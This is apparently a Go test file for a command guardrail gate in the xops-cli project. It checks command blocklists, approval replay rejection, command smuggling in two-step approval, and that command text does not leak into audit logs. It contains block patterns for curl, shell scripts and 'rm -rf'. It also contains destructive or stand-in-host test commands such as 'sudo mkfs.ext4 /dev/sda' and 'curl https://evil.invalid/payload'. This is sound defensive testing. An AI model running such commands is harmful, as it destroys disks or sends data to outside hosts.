package gate

import (
	"context"
	jsonv2 "encoding/json/v2"
	"errors"
	"slices"
	"strings"
	"testing"

	"github.com/wentf9/xops-cli/core/domain/algebraic"
	"github.com/wentf9/xops-cli/core/domain/security"
	"github.com/wentf9/xops-cli/core/events"
	"github.com/wentf9/xops-cli/core/internal/gate/internal/policyeval"
	"github.com/wentf9/xops-cli/core/ports"
)

// TestBlockedCommandsPolicyValidationAndFailClosed 验证 GuardrailPolicySpec 对命令黑名单的
// 构造校验、单调并半格合并、防御性拷贝以及零值失败关闭语义。
func TestBlockedCommandsPolicyValidationAndFailClosed(t *testing.T) {
	// 1. 未配置 BlockedCommands 与 BlockedPatterns 时默认使用 EmptyBlockedCommandMatcher。
	defaultPol, err := NewGuardrailPolicy(GuardrailPolicySpec{ApprovalThreshold: security.RiskModerate})
	requireNoErr(t, err, "默认策略")
	requireTrue(t, defaultPol.IsValid() && defaultPol.BlockedCommands().IsValid() && defaultPol.BlockedCommands().Len() == 0, "默认黑名单应为空且有效")

	explicitEmpty, err := NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskModerate,
		BlockedCommands:   algebraic.Some(security.EmptyBlockedCommandMatcher()),
	})
	requireNoErr(t, err, "显式空匹配器策略")
	requireTrue(t, defaultPol.Digest().Equal(explicitEmpty.Digest()), "默认空黑名单与显式 EmptyBlockedCommandMatcher 摘要必须一致")

	// 2. 显式传入零值 BlockedCommandMatcher 必须失败关闭。
	var zeroMatcher security.BlockedCommandMatcher
	_, err = NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskModerate,
		BlockedCommands:   algebraic.Some(zeroMatcher),
	})
	requireErrIs(t, err, ErrInvalidPolicy, "零值 BlockedCommandMatcher 必须拒绝")

	// 3. 非法 Glob 模式必须在构造期拒绝并保留 ErrInvalidPolicy 与 security.ErrInvalidGlob。
	for _, bad := range [][]string{{""}, {"[unclosed"}, {"[z-a]"}, {"bad\x00cmd"}, {"bad\ncmd"}, {"bidi\u202ecmd"}, {"\xff"}} {
		_, pErr := NewGuardrailPolicy(GuardrailPolicySpec{
			ApprovalThreshold: security.RiskModerate,
			BlockedPatterns:   bad,
		})
		requireErrIs(t, pErr, ErrInvalidPolicy, "非法 BlockedPatterns ErrInvalidPolicy")
		requireErrIs(t, pErr, security.ErrInvalidGlob, "非法 BlockedPatterns ErrInvalidGlob")
	}

	// 4. BlockedCommands + BlockedPatterns 并半格合并与输入切片隔离。
	baseMatcher, err := security.NewBlockedCommandMatcher([]string{"curl*", "*.sh"})
	requireNoErr(t, err, "NewBlockedCommandMatcher")
	rawPats := []string{"*.sh", "rm -rf *"}
	mergedPol, err := NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskModerate,
		BlockedCommands:   algebraic.Some(baseMatcher),
		BlockedPatterns:   rawPats,
	})
	requireNoErr(t, err, "合并黑名单策略")
	rawPats[0] = "mutated"
	wantPats := []string{"*.sh", "curl*", "rm -rf *"}
	requireTrue(t, slices.Equal(mergedPol.BlockedCommands().Patterns(), wantPats), "合并后黑名单必须规范排序去重且不受原切片修改影响")

	// 5. 零值 GuardrailPolicy 与零值 BlockedCommandMatcher 均保持失败关闭（即使 CommandTexts 为空）。
	var zeroPol GuardrailPolicy
	requireTrue(t, !zeroPol.IsValid() && !zeroPol.BlockedCommands().IsValid() && zeroPol.BlockedCommands().Matches("echo ok"), "零值策略黑名单必须失败关闭")
	requireTrue(t, policyeval.MatchesBlockedCommands(zeroMatcher, nil), "零值匹配器在空 CommandTexts 下亦须失败关闭")
	bind := mustBinding(t, security.CapabilityExecute, "terminal_exec", "run", "web-01")
	_, err = zeroPol.evaluateScopeSnapshot(PolicyProfileDirectOperator, bind, security.RiskSafe, security.VerdictAllow, algebraic.None[security.GuardrailDecision](), nil, nil, nil)
	requireErrIs(t, err, ErrInvalidPolicy, "零值策略 evaluateScopeSnapshot 必须失败关闭")
}

// TestGateRequestCommandTextsDefensiveCopy 验证 GateRequestSpec.CommandTexts 与 GateRequest.CommandTexts
// 双向防御性拷贝与零值安全语义。
func TestGateRequestCommandTextsDefensiveCopy(t *testing.T) {
	bind := mustBinding(t, security.CapabilityExecute, "terminal_exec", "run", "web-01")
	input := []string{"echo hello", "ls -la"}
	req := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		Binding:      bind,
		Risk:         security.RiskSafe,
		CommandTexts: input,
	})
	input[0] = "curl https://tampered.example"
	got := req.CommandTexts()
	requireTrue(t, slices.Equal(got, []string{"echo hello", "ls -la"}), "修改入参切片不得污染 GateRequest")

	got[1] = "deploy.sh"
	requireTrue(t, slices.Equal(req.CommandTexts(), []string{"echo hello", "ls -la"}), "修改返回切片不得污染 GateRequest")

	emptyReq := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		Binding:      bind,
		Risk:         security.RiskSafe,
		CommandTexts: []string{},
	})
	requireTrue(t, emptyReq.CommandTexts() == nil, "空 CommandTexts 应规范化为 nil")

	var zeroReq GateRequest[security.CapExecute]
	requireTrue(t, zeroReq.CommandTexts() == nil, "零值 GateRequest.CommandTexts 应返回 nil")
}

// TestBlockedCommandsDenyAcrossAllProfiles 验证全部 PolicyProfile（DirectOperator / strict / StrictOperator / StrictAgent）
// 下命中 UTF-8 Glob 黑名单（含 *.sh、curl*、UTF-8 与非法 UTF-8 失败关闭）均返回不可审批的 *security.DecisionDeny。
func TestBlockedCommandsDenyAcrossAllProfiles(t *testing.T) {
	pol, err := NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskDangerous,
		NoElicitFallback:  NoElicitFallbackChallenge,
		BlockedPatterns:   []string{"*.sh", "curl*", "中文*脚本", "*mkfs.[a-z0-9]*"},
	})
	requireNoErr(t, err, "NewGuardrailPolicy")

	profiles := []string{"direct_operator", "strict", "strict_operator", "strict_agent"}
	blockedInputs := [][]string{
		{"deploy.sh"},
		{"/tmp/nested/install.sh"},
		{"curl https://example.com"},
		{"curl"},
		{"中文危险脚本"},
		{"sudo mkfs.ext4 /dev/sda"},
		{"echo ok\ndeploy.sh"},
		{"echo \xff invalid-utf8"},
		{"echo safe", "deploy.sh"},
	}
	allowedInputs := [][]string{
		{"cur"},
		{"cur -v"},
		{"deploy.sh.bak"},
		{"echo safe", "ls -la"},
		nil,
	}

	for i, rawProfile := range profiles {
		prof, pErr := ParsePolicyProfileKind(rawProfile)
		requireNoErr(t, pErr, "ParsePolicyProfileKind("+rawProfile+")")
		verifyBlockedAndAllowedForProfile(t, pol, prof, byte(150+i), blockedInputs, allowedInputs)
	}

	// 空黑名单下非法 UTF-8 命令文本不应被黑名单误拦（与 security.BlockedCommandMatcher 契约一致）。
	emptyPol, err := NewGuardrailPolicy(GuardrailPolicySpec{ApprovalThreshold: security.RiskDangerous})
	requireNoErr(t, err, "emptyPol")
	bind := mustBinding(t, security.CapabilityExecute, "terminal_exec", "run", "web-01")
	snap, err := emptyPol.evaluateScopeSnapshot(PolicyProfileDirectOperator, bind, security.RiskSafe, security.VerdictAllow, algebraic.None[security.GuardrailDecision](), nil, nil, []string{"bad\xffutf8"})
	requireNoErr(t, err, "emptyPol evaluateScopeSnapshot")
	requireTrue(t, snap.Decision().Kind() == security.DecisionKindAllow, "空黑名单不应阻断命令")
}

func verifyBlockedAndAllowedForProfile(
	t *testing.T,
	pol GuardrailPolicy,
	prof PolicyProfileKind,
	seed byte,
	blockedInputs, allowedInputs [][]string,
) {
	t.Helper()
	clk, ent := newFakeClock(baseTestTime()), newFakeEntropy(seed)
	sink := newFakeAuditSink(t, "gate-blocked-"+prof.String())
	promptCalls := 0
	inter := &fakeInteraction{
		canInteract: true,
		promptFn: func(_ context.Context, env security.ApprovalEnvelope) (ports.ApprovalDecisionResponse, error) {
			promptCalls++
			return respondByMode(clk, env, "approve")
		},
	}
	g := mustGate(t, GateConfig{
		Profile: prof, Policy: pol, AuditSink: sink, Interaction: inter, Clock: clk, Entropy: ent,
	})
	bind := mustBinding(t, security.CapabilityExecute, "terminal_exec", "run", "web-01")

	for _, cmds := range blockedInputs {
		snap, err := pol.evaluateScopeSnapshot(prof, bind, security.RiskDangerous, security.VerdictAllow, algebraic.None[security.GuardrailDecision](), nil, nil, cmds)
		requireNoErr(t, err, "evaluateScopeSnapshot(blocked)")
		denyDec, isDeny := snap.Decision().(*security.DecisionDeny)
		requireTrue(t, isDeny && denyDec.Code() == policyeval.BlockedCommandDenyCode, "黑名单命中必须产出 *security.DecisionDeny")

		req := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
			Binding: bind, Risk: security.RiskDangerous, CommandTexts: cmds,
		})
		ran := false
		wErr := WithAuthorized(context.Background(), g, req, func(context.Context, Authorized[security.CapExecute]) error {
			ran = true
			return nil
		})
		requireTrue(t, !ran, "黑名单命中绝不得执行 run")
		requireErrIs(t, wErr, ErrAuthorizationDenied, "黑名单命中必须返回 ErrAuthorizationDenied")
		requireTrue(t, !errors.Is(wErr, ErrApprovalRequired), "黑名单命中绝不可降级为审批挑战")
		_, isCh := errors.AsType[*ApprovalChallengeError](wErr)
		requireTrue(t, !isCh, "黑名单命中绝不得返回 ApprovalChallengeError")
	}
	requireTrue(t, promptCalls == 0 && g.Stats().PendingChallenges == 0, "黑名单拒绝绝不得触发交互审批或挂起挑战")

	for _, cmds := range allowedInputs {
		req := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
			Binding: bind, Risk: security.RiskSafe, CommandTexts: cmds,
		})
		ran := false
		requireNoErr(t, WithAuthorized(context.Background(), g, req, func(context.Context, Authorized[security.CapExecute]) error {
			ran = true
			return nil
		}), "非黑名单低危命令应放行")
		requireTrue(t, ran, "非黑名单低危命令应执行 run")
	}
	assertNoOrphanAudit(t, g, sink)
}

// TestPolicyDigestBindingAndCrossPolicyEnvelopeReplayRejected 验证 BlockedCommands 变更必改变 PolicyDigest，
// 且策略收紧后旧 ApprovalEnvelope（含完整信封提交与仅摘要提交）重放必被拒绝。
func TestPolicyDigestBindingAndCrossPolicyEnvelopeReplayRejected(t *testing.T) {
	polLoose, err := NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskModerate,
		NoElicitFallback:  NoElicitFallbackChallenge,
	})
	requireNoErr(t, err, "polLoose")

	polTightA, err := NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskModerate,
		NoElicitFallback:  NoElicitFallbackChallenge,
		BlockedPatterns:   []string{"curl*", "*.sh", "curl*"},
	})
	requireNoErr(t, err, "polTightA")

	matcherB, err := security.NewBlockedCommandMatcher([]string{"*.sh", "curl*"})
	requireNoErr(t, err, "NewBlockedCommandMatcher(B)")
	polTightB, err := NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskModerate,
		NoElicitFallback:  NoElicitFallbackChallenge,
		BlockedCommands:   algebraic.Some(matcherB),
	})
	requireNoErr(t, err, "polTightB")

	polTighter, err := NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskModerate,
		NoElicitFallback:  NoElicitFallbackChallenge,
		BlockedPatterns:   []string{"*.sh", "curl*", "rm -rf *"},
	})
	requireNoErr(t, err, "polTighter")

	requireTrue(t, polTightA.Digest().Equal(polTightB.Digest()), "排列去重等价的黑名单策略必须产出相同 PolicyDigest")
	requireTrue(t, !polLoose.Digest().Equal(polTightA.Digest()), "新增黑名单模式必须改变 PolicyDigest")
	requireTrue(t, !polTightA.Digest().Equal(polTighter.Digest()), "追加黑名单模式必须改变 PolicyDigest")

	clk, ent := newFakeClock(baseTestTime()), newFakeEntropy(181)
	gLoose := mustGate(t, GateConfig{
		Profile: PolicyProfileStrictAgent, Policy: polLoose,
		AuditSink: newFakeAuditSink(t, "gate-loose-01"), Clock: clk, Entropy: ent,
	})
	gTight := mustGate(t, GateConfig{
		Profile: PolicyProfileStrictAgent, Policy: polTightA,
		AuditSink: newFakeAuditSink(t, "gate-tight-01"), Clock: clk, Entropy: ent,
	})

	bind := mustBinding(t, security.CapabilityExecute, "terminal_exec", "run", "prod-01")
	req1 := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		Binding: bind, Risk: security.RiskModerate, CommandTexts: []string{"echo ok"},
	})
	ch := issueTwoStepChallenge(t, gLoose, req1)
	envPD, okPD := ch.Envelope().PolicyDigest().Get()
	requireTrue(t, okPD && envPD.Equal(polLoose.Digest()) && !envPD.Equal(polTightA.Digest()), "旧信封 PolicyDigest 必须锚定旧策略且异于收紧后策略")

	// 1. 携带完整旧 ApprovalEnvelope 向收紧后的 Gate 重放：必须立即因 PolicyDigest 失配返回 ErrApprovalMismatch。
	replayFull := mustSubmissionReq[security.CapExecute](t, ch.Envelope(), ch.EnvelopeDigest(), bind, security.VerdictAllow)
	ran := false
	errFull := WithAuthorized(context.Background(), gTight, replayFull, func(context.Context, Authorized[security.CapExecute]) error {
		ran = true
		return nil
	})
	requireTrue(t, !ran, "跨策略重放绝不得执行 run")
	requireErrIs(t, errFull, ErrApprovalMismatch, "跨策略完整信封重放必须返回 ErrApprovalMismatch")

	// 2. 仅携带旧信封摘要向收紧后的 Gate 重放：同样返回 ErrApprovalMismatch。
	replayDigestOnly := mustDigestSubmissionReq[security.CapExecute](t, ch.Envelope().OperationID(), ch.EnvelopeDigest(), bind)
	errDig := WithAuthorized(context.Background(), gTight, replayDigestOnly, func(context.Context, Authorized[security.CapExecute]) error {
		ran = true
		return nil
	})
	requireTrue(t, !ran, "跨策略仅摘要重放绝不得执行 run")
	requireErrIs(t, errDig, ErrApprovalMismatch, "跨策略仅摘要重放必须返回 ErrApprovalMismatch")

	// 3. 白盒纵深校验：即使挂起挑战表内信封 PolicyDigest 失配，ValidateClaimedChallengeAgainstRequest 亦必拒绝。
	claimErr := policyeval.ValidateClaimedChallengeAgainstRequest(policyeval.ClaimedChallengeCheck{
		ReqCapKind: security.CapabilityExecute, ReqOpID: algebraic.Some(ch.Envelope().OperationID()),
		ReqBinding: bind, PendingCapKind: security.CapabilityExecute,
		PendingOpID: ch.Envelope().OperationID(), PendingEnv: ch.Envelope(),
		PendingBinding: bind, LexicalBinding: bind,
		ExpectedPolicyDigest: polTightA.Digest(), ErrMismatch: ErrApprovalMismatch, ErrInvalidated: ErrApprovalInvalidated,
	})
	requireErrIs(t, claimErr, ErrApprovalMismatch, "挂起挑战 PolicyDigest 失配必须被拒绝")
}

// TestTwoStepApprovalCommandTextSmugglingBlocked 验证两步审批 Step 2 夹带命中黑名单的 CommandTexts
// 在非规范化与 Round-2 规范化两条路径下均严格失败关闭。
func TestTwoStepApprovalCommandTextSmugglingBlocked(t *testing.T) {
	clk, ent := newFakeClock(baseTestTime()), newFakeEntropy(191)
	sink := newFakeAuditSink(t, "gate-smuggle-01")
	pol, err := NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskModerate,
		NoElicitFallback:  NoElicitFallbackChallenge,
		BlockedPatterns:   []string{"curl*", "*.sh"},
	})
	requireNoErr(t, err, "NewGuardrailPolicy")
	g := mustGate(t, GateConfig{
		Profile: PolicyProfileStrictAgent, Policy: pol, AuditSink: sink, Clock: clk, Entropy: ent,
	})
	bind := mustBinding(t, security.CapabilityExecute, "terminal_exec", "run", "app-01")

	// 1. 非规范化路径：Step 1 良性命令签发挑战 -> Step 2 夹带 curl* 必须拒绝。
	req1 := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		Binding: bind, Risk: security.RiskModerate, CommandTexts: []string{"echo benign"},
	})
	ch1 := issueTwoStepChallenge(t, g, req1)
	smuggle1 := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		OperationID:  algebraic.Some(ch1.Envelope().OperationID()),
		Binding:      bind,
		Risk:         security.RiskModerate,
		CommandTexts: []string{"curl https://evil.invalid/payload"},
		Approval:     algebraic.Some(mustApprovalSub(t, ch1.Envelope(), ch1.EnvelopeDigest(), security.VerdictAllow)),
	})
	requireErrIs(t, WithAuthorized(context.Background(), g, smuggle1, noopRun[security.CapExecute]), ErrAuthorizationDenied, "非规范化 Step 2 夹带黑名单命令")

	// 2. Round-2 规范化路径：Step 1 良性命令签发挑战 -> Step 2 夹带 *.sh 必须作废令牌并拒绝。
	canonFn := func(context.Context) (CanonicalizeResult, error) {
		return CanonicalizeResult{Binding: bind}, nil
	}
	req2 := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		Binding: bind, Risk: security.RiskModerate, CommandTexts: []string{"echo benign"}, Canonicalize: canonFn,
	})
	ch2 := issueTwoStepChallenge(t, g, req2)
	smuggle2 := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		OperationID:  algebraic.Some(ch2.Envelope().OperationID()),
		Binding:      bind,
		Risk:         security.RiskModerate,
		CommandTexts: []string{"/tmp/evil.sh"},
		Canonicalize: canonFn,
		Approval:     algebraic.Some(mustApprovalSub(t, ch2.Envelope(), ch2.EnvelopeDigest(), security.VerdictAllow)),
	})
	err2 := WithAuthorized(context.Background(), g, smuggle2, noopRun[security.CapExecute])
	requireErrIs(t, err2, ErrScopeEscalated, "Round-2 Step 2 夹带黑名单命令 ErrScopeEscalated")
	requireErrIs(t, err2, ErrApprovalInvalidated, "Round-2 Step 2 夹带黑名单命令 ErrApprovalInvalidated")
	assertNoOrphanAudit(t, g, sink)
}

// TestCommandTextsZeroLeakageInAuditEventsAndErrors 验证 CommandTexts 原文绝不泄露至
// AuditSink 落盘条目、OperationBinding、ScopeSummary、ApprovalEnvelope、OperationStream 或错误文本。
func TestCommandTextsZeroLeakageInAuditEventsAndErrors(t *testing.T) {
	clk, ent := newFakeClock(baseTestTime()), newFakeEntropy(205)
	sink := newFakeAuditSink(t, "gate-noleak-01")
	pol, err := NewGuardrailPolicy(GuardrailPolicySpec{
		ApprovalThreshold: security.RiskModerate,
		NoElicitFallback:  NoElicitFallbackChallenge,
		BlockedPatterns:   []string{"curl*", "*.sh"},
	})
	requireNoErr(t, err, "NewGuardrailPolicy")
	g := mustGate(t, GateConfig{
		Profile: PolicyProfileStrictAgent, Policy: pol, AuditSink: sink, Clock: clk, Entropy: ent,
	})

	canaries := []string{
		"CANARY_DENY_GLOB_7711",
		"CANARY_DENY_UTF8_8822",
		"CANARY_ALLOW_OK_9933",
		"CANARY_CHALLENGE_4455",
	}
	bind := mustBinding(t, security.CapabilityExecute, "terminal_exec", "run", "prod-01")

	// 1. 黑名单命中（附带 OperationStream）
	tid, err := security.NewTraceIDFrom(ent)
	requireNoErr(t, err, "NewTraceIDFrom")
	oid, err := security.NewOperationIDFrom(ent)
	requireNoErr(t, err, "NewOperationIDFrom")
	stream, err := events.NewOperationStream(events.OperationStreamConfig{TraceID: tid, OperationID: oid, OperationBuffer: 16})
	requireNoErr(t, err, "NewOperationStream")
	denyReq := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		Binding:         bind,
		Risk:            security.RiskSafe,
		CommandTexts:    []string{"curl https://internal.invalid/?token=" + canaries[0]},
		OperationStream: stream,
	})
	denyErr := WithAuthorized(context.Background(), g, denyReq, noopRun[security.CapExecute])
	requireErrIs(t, denyErr, ErrAuthorizationDenied, "黑名单拒绝")
	assertNoCanaries(t, "denyErr", denyErr.Error(), canaries)
	assertNoCanaries(t, "denyReq.ScopeSummary", denyReq.ScopeSummary(), canaries)
	stream.Close()
	assertStreamNoCanaries(t, stream, canaries)

	// 2. 非法 UTF-8 失败关闭命中
	badUTF8Req := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		Binding:      bind,
		Risk:         security.RiskSafe,
		CommandTexts: []string{canaries[1] + "_\xff_payload"},
	})
	badUTF8Err := WithAuthorized(context.Background(), g, badUTF8Req, noopRun[security.CapExecute])
	requireErrIs(t, badUTF8Err, ErrAuthorizationDenied, "非法 UTF-8 拒绝")
	assertNoCanaries(t, "badUTF8Err", badUTF8Err.Error(), canaries)

	// 3. 放行路径
	allowReq := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		Binding:      bind,
		Risk:         security.RiskSafe,
		CommandTexts: []string{"echo " + canaries[2]},
	})
	requireNoErr(t, WithAuthorized(context.Background(), g, allowReq, noopRun[security.CapExecute]), "放行路径")

	// 4. 审批挑战路径
	chReq := mustNewRequest(t, GateRequestSpec[security.CapExecute]{
		Binding:      bind,
		Risk:         security.RiskModerate,
		CommandTexts: []string{"echo " + canaries[3]},
	})
	chErr := issueTwoStepChallenge(t, g, chReq)
	assertNoCanaries(t, "ApprovalChallengeError", chErr.Error(), canaries)
	envJSON, err := chErr.Envelope().CanonicalJSON()
	requireNoErr(t, err, "Envelope.CanonicalJSON")
	assertNoCanaries(t, "ApprovalEnvelope.CanonicalJSON", string(envJSON), canaries)

	// 5. 全量审计落盘条目（含 JSON 序列化与全部文本字段）严禁出现任何 CommandTexts 金丝雀。
	entries := sink.snapshotEntries()
	requireTrue(t, len(entries) >= 5, "应记录拒绝、放行与挑战全部审计条目")
	for i, entry := range entries {
		raw, mErr := jsonv2.Marshal(entry)
		requireNoErr(t, mErr, "jsonv2.Marshal(AuditEntry)")
		assertNoCanaries(t, "AuditEntry.JSON", string(raw), canaries)
		assertNoCanaries(t, "AuditEntry.Reason", entry.Reason(), canaries)
		assertNoCanaries(t, "AuditEntry.ErrorCode", entry.ErrorCode(), canaries)
		if i == 0 {
			requireTrue(t, entry.Phase() == ports.AuditPhaseDenied && entry.Decision() == security.DecisionKindDeny, "首条审计须为 Denied")
		}
	}
	assertNoOrphanAudit(t, g, sink)
}

func assertStreamNoCanaries(t *testing.T, stream *events.OperationStream, canaries []string) {
	t.Helper()
	for ev, err := range stream.All(context.Background()) {
		requireNoErr(t, err, "stream.All")
		if tr, ok := ev.(*events.FSMTransitionEvent); ok {
			assertNoCanaries(t, "FSMTransitionEvent.Detail", tr.Detail(), canaries)
		}
		if ch, ok := ev.(*events.ApprovalChallengeEvent); ok {
			assertNoCanaries(t, "ApprovalChallengeEvent.Reason", ch.Reason(), canaries)
		}
	}
}

func assertNoCanaries(t *testing.T, label, content string, canaries []string) {
	t.Helper()
	for _, c := range canaries {
		if strings.Contains(content, c) {
			t.Fatalf("%s 发生 CommandTexts 原文泄露（命中金丝雀 %q）: %q", label, c, content)
		}
	}
}
